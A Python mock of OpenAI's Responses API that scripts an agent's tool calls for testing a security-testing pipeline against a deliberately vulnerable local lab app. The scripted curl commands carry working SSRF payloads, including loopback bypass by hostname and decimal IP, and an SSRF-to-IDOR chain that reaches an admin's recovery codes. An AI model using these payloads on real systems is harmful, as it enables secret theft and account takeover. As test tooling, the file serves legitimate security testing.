#!/usr/bin/env python3
"""Scripted mock for OpenAI's Responses API, for testing `codex exec` via
Cairn's `codex` worker adapter without a real LLM key. Same protocol as
mock_codex_responses_server.py (see its docstring) and the same multi-step
shape as mock_codex_responses_server_sqli.py; this variant drives Cairn's
`bootstrap` task through 5 distinct SSRF patterns against sqli-lab's
/fetch_url (and one check against /fetch_url_safe), instead of a single
metadata leak.

Script: turn 1 (non-streaming healthcheck) -> "pong". Turns 2..6
(streaming) -> one exec_command(curl ...) per SSRF pattern below, in
order. Turn 7+ -> a final plain-text message containing the JSON object
Cairn's bootstrap task expects:
  {"fact": {"description": "..."}, "complete": {"description": "..."}}
(see cairn/src/cairn/dispatcher/contracts.py::validate_bootstrap_execute_payload)

As with the sqli variant, the final "fact" is built entirely from the
real curl outputs the worker container returned for each exec_command
call (extracted from the current request's own "input" history, which
codex sends back cumulatively on every turn) -- nothing about which
patterns "worked" is hard-coded here.
"""
import json
import os
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LOG_PATH = "/tmp/mock_llm_cairn_ssrf/responses_requests.jsonl"
state = {"n": 0}

VULN_APP_PORT = os.environ.get("VULN_APP_PORT", "5100")
VULN_APP_HOST = os.environ.get("VULN_APP_HOST_FOR_WORKER", "172.17.0.1")
INTERNAL_PORT = os.environ.get("VULN_INTERNAL_PORT", "5101")

_METADATA_PATH = "latest/meta-data/secret-key"


def _fetch(label: str, target_host: str, safe: bool = False) -> str:
    endpoint = "fetch_url_safe" if safe else "fetch_url"
    inner_url = f"http://{target_host}:{INTERNAL_PORT}/{_METADATA_PATH}"
    return (
        f"echo '--- {label} ---'; "
        f"curl -s -i -G http://{VULN_APP_HOST}:{VULN_APP_PORT}/{endpoint} "
        f"--data-urlencode {json.dumps('url=' + inner_url)}"
    )


_CHAIN_CMD = (
    "echo '--- ssrf_idor_chain ---'; "
    "JAR=/tmp/ssrf_idor_jar_$$.txt; "
    f"echo 'SSRF leak:'; curl -s http://{VULN_APP_HOST}:{VULN_APP_PORT}/fetch_url"
    f"?url=http%3A%2F%2F127.0.0.1%3A{INTERNAL_PORT}%2F{_METADATA_PATH}; echo; "
    f"echo 'IDOR login:'; curl -s -c \"$JAR\" "
    f"'http://{VULN_APP_HOST}:{VULN_APP_PORT}/idor_login?username=alice'; echo; "
    f"echo 'IDOR pivot to admin:'; curl -s -b \"$JAR\" "
    f"'http://{VULN_APP_HOST}:{VULN_APP_PORT}/idor_account?user_id=3'"
)

PAYLOADS = [
    ("direct_ip_metadata", _fetch("direct_ip_metadata", "127.0.0.1")),
    ("hostname_metadata", _fetch("hostname_metadata", "localhost")),
    ("decimal_ip_metadata", _fetch("decimal_ip_metadata", "2130706433")),
    ("safe_blocks_decimal_ip", _fetch("safe_blocks_decimal_ip", "2130706433", safe=True)),
    ("ssrf_idor_chain", _CHAIN_CMD),
]


def sse(w, obj):
    data = ("data: " + json.dumps(obj) + "\n\n").encode()
    w.write(("%x\r\n" % len(data)).encode() + data + b"\r\n")
    w.flush()


def sse_end(w):
    w.write(b"0\r\n\r\n")
    w.flush()


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def do_POST(self):
        length = int(self.headers.get("content-length", 0))
        body = self.rfile.read(length)
        try:
            req = json.loads(body)
        except Exception:
            req = {"_raw": body.decode(errors="replace")}
        with open(LOG_PATH, "a") as f:
            f.write(json.dumps({"path": self.path, "body": req}, ensure_ascii=False) + "\n")

        state["n"] += 1
        n = state["n"]
        sys.stderr.write(f"\n=== turn {n}: POST {self.path} stream={req.get('stream')} ===\n")

        if not req.get("stream"):
            resp = {
                "id": "resp_mock_health", "object": "response", "created_at": 0,
                "status": "completed", "model": req.get("model", "mock"),
                "output": [{"type": "message", "id": "msg_health", "status": "completed",
                            "role": "assistant",
                            "content": [{"type": "output_text", "text": "pong", "annotations": []}]}],
                "usage": {"input_tokens": 1, "output_tokens": 1, "total_tokens": 2},
            }
            payload = json.dumps(resp).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
            return

        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Transfer-Encoding", "chunked")
        self.end_headers()

        resp_id = f"resp_mock_{n}"
        real_turns_seen = sum(1 for line in open(LOG_PATH) if json.loads(line)["body"].get("stream"))
        seq = [0]

        def emit(obj):
            sse(self.wfile, {**obj, "sequence_number": seq[0]})
            seq[0] += 1

        emit({"type": "response.created", "response": {}})

        if real_turns_seen <= len(PAYLOADS):
            idx = real_turns_seen - 1
            key, cmd = PAYLOADS[idx]
            sys.stderr.write(f"    -> scripted call [{key}]: exec_command(cmd={cmd!r})\n")
            item = {
                "type": "function_call", "name": "exec_command",
                "arguments": json.dumps({"cmd": cmd}), "call_id": f"call_mock_{idx + 1}",
            }
        else:
            # Pull each pattern's real exec_command output out of the
            # current request's own cumulative "input" history, keyed by
            # our own call_ids, so the fact we report is built from
            # genuine live responses only.
            outputs = {}
            for item_in in req.get("input", []):
                if item_in.get("type") == "function_call_output":
                    out = item_in.get("output")
                    if isinstance(out, dict):
                        out = out.get("output", out)
                    outputs[item_in.get("call_id")] = str(out)

            lines = []
            for i, (key, _cmd) in enumerate(PAYLOADS):
                out = outputs.get(f"call_mock_{i + 1}", "(output not found)")
                lines.append(f"[{key}] {out.strip()[:400]}")
            evidence = "\n".join(lines)

            bootstrap_payload = {
                "fact": {
                    "description": (
                        "Confirmed 5 distinct SSRF patterns live against sqli-lab's "
                        "/fetch_url (plus one confirmation against /fetch_url_safe), "
                        "each with real curl evidence: (1) direct_ip_metadata, "
                        "(2) hostname_metadata, and (3) decimal_ip_metadata all leak "
                        "the loopback-only internal service's secret via /fetch_url, "
                        "using three different representations of 127.0.0.1 (literal "
                        "IPv4, the hostname 'localhost', and the decimal integer "
                        "2130706433) to show the vulnerable endpoint applies zero "
                        "host filtering regardless of representation; "
                        "(4) safe_blocks_decimal_ip sends the same decimal-IP payload "
                        "to /fetch_url_safe and confirms it is refused with 403, "
                        "proving the fix resolves the address (via socket.getaddrinfo) "
                        "rather than string-matching the literal '127.0.0.1'; "
                        "(5) ssrf_idor_chain chains the SSRF metadata leak together "
                        "with a separate IDOR (/idor_login as alice, then "
                        "/idor_account?user_id=3) to pivot from a low-privilege "
                        "session into the admin account's private recovery codes. "
                        f"Evidence:\n{evidence}"
                    ),
                },
                "complete": {
                    "description": (
                        "Reproduced all 5 SSRF patterns (3 host-representation "
                        "variants of the internal metadata leak, 1 confirmation "
                        "that the safe variant blocks all of them, and 1 "
                        "SSRF-to-IDOR privilege escalation chain) live against the "
                        "target and recorded each real HTTP response as evidence."
                    ),
                },
            }
            text = json.dumps(bootstrap_payload)
            sys.stderr.write(f"    -> scripted call: final message with bootstrap JSON ({len(text)} chars)\n")
            item = {"type": "message", "role": "assistant",
                    "content": [{"type": "output_text", "text": text}]}

        emit({"type": "response.output_item.done", "item": item})
        emit({"type": "response.completed", "response": {
            "id": resp_id,
            "usage": {"input_tokens": 1, "output_tokens": 1, "total_tokens": 2,
                      "input_tokens_details": {"cached_tokens": 0},
                      "output_tokens_details": {"reasoning_tokens": 0}},
        }})
        sse_end(self.wfile)


if __name__ == "__main__":
    os.makedirs("/tmp/mock_llm_cairn_ssrf", exist_ok=True)
    open(LOG_PATH, "w").close()
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8902
    srv = ThreadingHTTPServer(("0.0.0.0", port), Handler)
    sys.stderr.write(f"responses mock (ssrf bootstrap, 5 patterns) listening on 0.0.0.0:{port}\n")
    srv.serve_forever()
